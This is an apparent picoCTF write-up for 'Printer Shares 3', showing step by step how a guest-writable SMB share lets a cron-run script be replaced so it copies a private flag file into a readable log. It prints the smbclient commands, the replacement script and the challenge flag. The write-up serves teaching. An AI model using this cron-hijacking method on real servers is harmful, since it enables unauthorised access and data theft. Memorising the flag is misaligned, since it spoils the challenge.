# Printer Shares 3 — picoCTF Writeup

- **Source URL:** https://medium.com/@may.hack/printer-shares-3-picoctf-writeup-b3090a3ad622?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260429100412/https://medium.com/@may.hack/printer-shares-3-picoctf-writeup-b3090a3ad622
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13421 (id 13421)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Printer Shares 3 — picoCTF Writeup

## Challenge Description

Concepts You Must Know (Quick)

## 🔹 SMB (Server Message Block)

- Used for file/printer sharing on networks
- We use `smbclient` to interact with it

## 🔹 Cron Job

- Runs scripts automatically at intervals
- If script is writable → attacker can modify it

## 🔹 Key Idea

👉 Modify a script that runs automatically → make it leak the flag

## Step-by-Step Exploitation (Follow Exactly)

## Step 1 — Install SMB Tool

`sudo apt install smbclient -y`
👉 Installs tool to interact with SMB shares

## Step 2 — List Available Shares

`smbclient -L //dolphin-cove.picoctf.net -p 55673 -N`
## Command Breakdown:

- `-L` → list shares
- `//host` → target server
- `-p 55673` → port
- `-N` → no password (guest access)

## Output:

👉 Found:

- Public → `shares`
- Private → `secure-shares`

## Step 3 — Access Public Share

`smbclient //dolphin-cove.picoctf.net/shares -p 55673 -N`
👉 Opens interactive SMB session

Now run:

`ls`
## Output:

👉 Important files found

## Step 4 — Download Files

```
get script.sh
get cron.log
```
👉 Downloads files to your system

Now exit:

`exit`
## Step 5 — Analyze Script

`cat script.sh`
## Output:

👉 Key insight:

- Script runs automatically
- Output goes to `cron.log`

## Step 6 — Understand the Attack

👉 If we change `script.sh`:

- Cron will run OUR code
- Output goes to `cron.log`
- We can read it

🔥 This is **Cron Job Hijacking**

## Step 7 — Create Malicious Script

Create file:

`nano script.sh`
Paste:

```
#!/bin/bash
echo "Health Check: $(date)"
cat /challenge/secure-shares/flag.txt >> /challenge/shares/cron.log 2>&1
```
## Explanation:

- `cat` → reads file
- `>>` → appends output
- `2>&1` → include errors

👉 This writes flag into `cron.log`

## Step 8 — Upload Script

`smbclient //dolphin-cove.picoctf.net/shares -p 55673 -N -c "put script.sh"`
## Explanation:

- `-c` → run command directly
- `put` → upload file

## Step 9 — Wait for Cron

`sleep 65`
👉 Wait \~1 minute (cron runs every minute)

## Step 10 — Download Updated Log

`smbclient //dolphin-cove.picoctf.net/shares -p 55673 -N -c "get cron.log"`
## Step 11 — Read the Flag

`cat cron.log`
## Output:

`picoCTF{5mb_pr1nter_5h4re5_r3v3r53_58ec9c20}`
🎉 **FLAG CAPTURED**

## Why This Works

- Public share allows writing
- Script executed automatically
- Script has access to private files
- Output stored in accessible location

👉 We used server itself to leak data

## Attack Summary (Simple)

1. Find SMB service
2. Access public share
3. Download script
4. Modify script
5. Upload script
6. Wait for execution
7. Read flag from log

## Key Learnings

- Always check writable files in network shares
- Cron jobs can be dangerous if misconfigured
- Logs can be used for data exfiltration
- SMB misconfiguration = serious risk

## Final Flag

`picoCTF{5mb_pr1nter_5h4re5_r3v3r53_58ec9c20}`
## Conclusion

This challenge shows a real-world vulnerability:

👉 **Writable scripts + automated execution = full compromise**

Even a small misconfiguration can lead to complete data exposure.

## 📬 Stay Connected

If you found this helpful and want to learn more about **web security, hands-on labs**, feel free to follow me for upcoming posts.

✍️ Follow me for more cybersecurity write-ups

🔗 **LinkedIn** — [codermayank](https://www.linkedin.com/in/codermayank/)

📸 **Instagram** — [@mayhack\_](http://instagram.com/mayhack_)

Tags: #BugBounty #EthicalHacking #ChatGPT #CyberSecurity #AIforSecurity #PenetrationTesting #HackerOne #Bugcrowd #WebSecurity #InfoSec
